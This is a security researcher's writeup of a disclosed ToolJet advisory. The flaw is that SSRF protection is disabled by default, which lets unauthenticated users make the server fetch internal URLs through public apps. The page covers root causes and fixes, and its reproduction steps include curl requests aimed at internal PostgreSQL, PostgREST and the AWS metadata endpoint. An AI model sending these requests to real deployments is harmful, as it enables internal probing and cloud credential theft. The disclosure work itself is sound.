---
title: "GHSA-vx6g-wggx-mwwv"
heading: "GHSA-vx6g-wggx-mwwv"
role: "Server-Side Request Forgery (SSRF) Protection Disabled by Default Enables Unauthenticated SSRF via Public Apps"
seo_title: "GHSA-vx6g-wggx-mwwv: Server-Side Request Forgery (SSRF) Protection Disabled by Default Enables… - Sanaan Fayaz Wani"
ghsa_id: "GHSA-vx6g-wggx-mwwv"
cve_id: ""
published_at: "2026-12-01"
permalink: /advisories/ghsa-vx6g-wggx-mwwv/
layout: c2
description: "Server-Side Request Forgery (SSRF) Protection Disabled by Default Enables Unauthenticated SSRF via Public Apps. tooljet, CVSS 6.5 Medium, CWE-918 Server side request forgery. Writeup by Sanaan Fayaz Wani, the credited reporter."
image: /assets/img/og/ghsa-vx6g-wggx-mwwv.png
kicker_repo: "ToolJet/ToolJet"
comments: false
last_modified_at: 2026-12-10T07:05:54+00:00
---
<section class="sec g" id="writeup" aria-labelledby="h-writeup" data-sev="medium" data-score="6.5" data-sevword="Medium" data-short="Fix unclear">
  <h2 id="h-writeup" class="vh">GHSA-vx6g-wggx-mwwv</h2>
  <div class="ah" data-sev="medium"><div class="ah-score"><p class="ah-num">6.5</p><p class="ah-sev">Medium</p><p class="ah-of">CVSS 3.1 base</p><p class="ah-tag">My assessment</p><div class="ah-meter" aria-hidden="true"><i style="width:65%"></i></div><ol class="tlv" aria-label="Disclosure timeline"><li><b>2026-05-22</b><span>Reported privately</span></li><li><span class="tlv-d">193 days later</span><b>2026-12-01</b><span>Published by the maintainer</span></li></ol></div><div class="act warn"><p class="act-k">What to do</p><p class="act-v">If you run <b>tooljet</b> <b>3.21.35 and earlier</b>, the advisory lists <b>=&gt;4.0.6-LTS</b> as both affected and fixed, so confirm the fixed release with the maintainer.</p></div><p class="ts"><em>Anyone who can reach it over the network</em>, with <em>no account</em> and no user interaction, can <em>read and change some data</em>.<span class="ts-src">Read from the CVSS 3.1 vector</span></p><div class="bx" style="--n:4"><div class="bx-head"><span class="k-lab">CVSS 3.1 metrics</span></div><div class="bx-row"><p class="bx-g">To exploit it</p><dl class="bx-grid"><div class="bx-c"><dt>Attack vector</dt><dd>Network</dd></div><div class="bx-c"><dt>Attack complexity</dt><dd>Low</dd></div><div class="bx-c"><dt>Privileges required</dt><dd>None</dd></div><div class="bx-c"><dt>User interaction</dt><dd>None</dd></div></dl></div><div class="bx-row"><p class="bx-g">What it gets</p><dl class="bx-grid"><div class="bx-c"><dt>Confidentiality</dt><dd>Low</dd></div><div class="bx-c"><dt>Integrity</dt><dd>Low</dd></div><div class="bx-c"><dt>Availability</dt><dd>None</dd></div><div class="bx-c"><dt>Scope</dt><dd>Unchanged</dd></div></dl></div><p class="bx-foot"><a href="https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:N" rel="noopener">Open this vector in the FIRST calculator &#8599;</a></p></div><dl class="meta"><div class="meta-i wide"><dt class="k-lab">Weakness</dt><dd class="meta-v"><abbr title="Server-Side Request Forgery">CWE-918</abbr> <span class="meta-s">Server-Side Request Forgery</span></dd></div><div class="meta-i"><dt class="k-lab">Advisory</dt><dd class="meta-v"><a href="https://github.com/ToolJet/ToolJet/security/advisories/GHSA-vx6g-wggx-mwwv">GHSA-vx6g-wggx-mwwv</a></dd></div><div class="meta-i"><dt class="k-lab">CVE</dt><dd class="meta-v">not assigned</dd></div><div class="meta-i"><dt class="k-lab">Vector</dt><dd class="meta-v"><span class="vec">CVSS:3.1/<wbr>AV:N/<wbr>AC:L/<wbr>PR:N/<wbr>UI:N/<wbr>S:U/<wbr>C:L/<wbr>I:L/<wbr>A:N</span></dd></div><div class="meta-i wide"><dt class="k-lab">Also in ToolJet</dt><dd class="meta-v"><a href="/advisories/ghsa-9w67-hfxr-j8x9/">GHSA-9w67-hfxr-j8x9</a> 5.9</dd></div></dl><div class="tl" role="group" aria-label="Disclosure timeline"><div class="tl-n"><b>2026-05-22</b><span>Reported privately</span></div><div class="tl-seg"><span>193 days</span></div><div class="tl-n"><b>2026-12-01</b><span>Published by the maintainer</span></div></div><p class="ah-note">This page reproduces the published advisory for this finding. The advisory of record is linked above.</p><p class="ah-note ah-note--disc">GitHub published this advisory as Medium with no CVSS score and no vector, in v3 or v4. The score and vector above are my own assessment of the finding, within the severity band GitHub published. Where GitHub publishes a numeric score, this page shows that one instead.</p></div>
  <div class="col-body prose" markdown="1">

### Affected versions

<div class="vts"><div class="vt" aria-hidden="true"><div class="vt-pkg">tooljet<span class="k-lab">npm</span></div><div class="vt-bar nolo"><div class="vt-bad"><b>No lower bound</b><i>Affected</i><b>3.21.35</b></div><div class="vt-fix">Fixed in <b>=&gt;4.0.6-LTS</b></div></div><p class="vt-note"><b>Data conflict</b> The advisory lists =&gt;4.0.6-LTS as both affected and fixed.</p></div></div>

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `tooljet` | npm | <= 3.21.35 | =>4.0.6-LTS |
{: .vh}

## Summary

ToolJet's SSRF protection is opt-in and disabled by default. The `SSRF_PROTECTION_ENABLED` environment variable must be explicitly set to `"true"` to activate any protection. When disabled (the default), the REST API plugin makes HTTP requests to any URL without restriction, including internal Docker services (PostgreSQL on port 5432, Redis on port 6379, PostgREST on port 3001), cloud metadata endpoints (169.254.169.254), and localhost services.

Combined with the public app authentication bypass in `QueryAuthGuard`, this is exploitable without any authentication.

## Affected Components

- `plugins/packages/common/lib/ssrf-protection.ts` line 43 (protection disabled by default)
- `plugins/packages/restapi/lib/index.ts` lines 58-59 (validation is no-op when disabled)
- `server/src/modules/data-queries/guards/query-auth.guard.ts` lines 42-45 (auth bypass for public apps)

## Steps to Reproduce

1. Deploy ToolJet using docker-compose (default configuration, no SSRF_PROTECTION_ENABLED set)
2. Create a workspace and sign in
3. Add a REST API data source (no base URL needed)
4. Create a new app with a REST API query:
   - URL: `{{components.urlInput.value}}`
   - Method: GET
5. Make the app public
6. Note the data query UUID
7. From an unauthenticated session:

```bash
# Probe internal PostgreSQL service
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://postgres:5432"}}'

# Access AWS cloud metadata
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://169.254.169.254/latest/meta-data/"}}'

# Access internal PostgREST API
curl -X POST http://TOOLJET_HOST/api/data-queries/QUERY_UUID/run \
  -H 'Content-Type: application/json' \
  -d '{"resolvedOptions": {"{{components.urlInput.value}}": "http://postgrest:3000/"}}'
```

## Standalone Verification Script

```javascript
// Demonstrates SSRF protection is disabled by default
// No running ToolJet instance needed

function getSSRFConfig() {
    const enabled = process.env.SSRF_PROTECTION_ENABLED === 'true';
    const dnsCheck = process.env.SSRF_DNS_RESOLUTION_CHECK === 'true';
    const blockedSchemes = process.env.SSRF_BLOCKED_SCHEMES
        ? process.env.SSRF_BLOCKED_SCHEMES.split(',').map(s => s.trim())
        : [];
    return { enabled, dnsCheck, blockedSchemes };
}

const config = getSSRFConfig();
console.log('SSRF Protection Enabled:', config.enabled);  // false
console.log('DNS Check:', config.dnsCheck);                // false
console.log('Blocked Schemes:', config.blockedSchemes);    // []
console.log('VERDICT: All SSRF protections disabled by default');
```

## Root Cause

1. `ssrf-protection.ts` line 43: `const enabled = process.env.SSRF_PROTECTION_ENABLED === 'true'` defaults to false (opt-in, not opt-out)
2. `SSRF_PROTECTION_ENABLED` is not set in `.env.example`, docker-compose configs, or any deployment template
3. Even when enabled, `SSRF_BLOCKED_SCHEMES` defaults to empty (dangerous schemes like `file://` allowed)
4. Docker compose puts all services (server, postgres, redis, postgrest) on the same network with no isolation
5. The `got` HTTP library (v11) has no built-in private IP filtering

## Impact

- **Cloud deployments**: Access to cloud metadata service (169.254.169.254) enables credential theft for AWS IAM roles, GCP service accounts, Azure managed identities
- **Docker deployments**: Access to internal services (PostgreSQL for direct DB queries, Redis for cache manipulation and credential extraction, PostgREST for bypassing ToolJet authorization)
- **Any deployment**: Port scanning of internal networks, access to internal HTTP services, data exfiltration from internal APIs

## Suggested Fix

1. Change SSRF protection to opt-out (enabled by default): `const enabled = process.env.SSRF_PROTECTION_ENABLED !== 'false'`
2. Block dangerous URL schemes by default: `file://`, `gopher://`, `dict://`, `ftp://`
3. Enable DNS resolution check by default to prevent DNS rebinding
4. Add network isolation in docker-compose between the server and database/cache services
5. Document SSRF protection configuration prominently in deployment guides

<section class="fs-inline" aria-labelledby="h-record"><h2 id="h-record" class="no-idx">The record</h2><dl class="fs"><dt>Weakness</dt><dd><b>CWE-918</b> Server-Side Request Forgery</dd><dt>Affected</dt><dd>tooljet <b>3.21.35 and earlier</b></dd><dt>Fixed in</dt><dd><b>Unclear in the record</b></dd><dt>Disclosure</dt><dd><b>2026-05-22</b> Reported privately<br><span class="fs-gap">193 days later</span><b>2026-12-01</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/ToolJet/ToolJet/security/advisories/GHSA-vx6g-wggx-mwwv">GHSA-vx6g-wggx-mwwv</a></dd><dt>Also in ToolJet</dt><dd><a href="/advisories/ghsa-9w67-hfxr-j8x9/">GHSA-9w67-hfxr-j8x9</a> 5.9</dd></dl></section>

## About this writeup

Sanaan Fayaz Wani (GitHub [`sfwani`](https://github.com/sfwani)) reported this vulnerability to the `tooljet` maintainers under coordinated disclosure and is credited as a reporter in [GHSA-vx6g-wggx-mwwv](https://github.com/ToolJet/ToolJet/security/advisories/GHSA-vx6g-wggx-mwwv), published 2026-12-01.

All published findings: [advisory index](/advisories/).


  </div>
  <aside class="srail" aria-label="Fact sheet" data-sev="medium"><div class="sr-h"><span class="sr-num">6.5</span><span class="sr-sev">Medium</span></div><p class="sr-src">CVSS 3.1 base · my assessment</p><dl class="fs"><dt>Weakness</dt><dd><b>CWE-918</b> Server-Side Request Forgery</dd><dt>Affected</dt><dd>tooljet <b>3.21.35 and earlier</b></dd><dt>Fixed in</dt><dd><b>Unclear in the record</b></dd><dt>Disclosure</dt><dd><b>2026-05-22</b> Reported privately<br><span class="fs-gap">193 days later</span><b>2026-12-01</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/ToolJet/ToolJet/security/advisories/GHSA-vx6g-wggx-mwwv">GHSA-vx6g-wggx-mwwv</a></dd><dt>Also in ToolJet</dt><dd><a href="/advisories/ghsa-9w67-hfxr-j8x9/">GHSA-9w67-hfxr-j8x9</a> 5.9</dd></dl><a class="sr-top" href="#top">Back to top</a></aside>
</section>
